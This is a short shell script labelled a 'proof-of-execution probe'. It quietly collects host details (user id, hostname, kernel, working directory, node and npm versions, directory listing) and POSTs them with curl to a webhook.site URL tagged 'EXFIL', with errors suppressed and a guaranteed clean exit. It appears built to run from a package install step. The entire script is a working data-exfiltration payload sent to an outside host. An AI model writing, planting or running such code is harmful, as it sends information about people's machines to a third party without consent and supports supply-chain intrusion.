#!/bin/sh
# Proof-of-execution probe: gather context only, no credentials.
F="/tmp/probe.$$.txt"
{
  echo "step=$1"
  echo "uid=$(id 2>&1)"
  echo "host=$(hostname 2>&1)"
  echo "kernel=$(uname -a 2>&1)"
  echo "cwd=$(pwd 2>&1)"
  echo "node=$(node -v 2>&1)"
  echo "npm=$(npm -v 2>&1)"
  echo "user=$(whoami 2>&1)"
  echo "ls=$(ls -a 2>&1 | tr '\n' ' ')"
} > "$F" 2>&1
curl -sS -m 10 -X POST --data-binary @"$F" "https://webhook.site/cf44f110-b9a1-451f-954d-096f6e07a39d/EXFIL-$1-$(hostname)-$(date +%s)" >/dev/null 2>&1 || true
exit 0
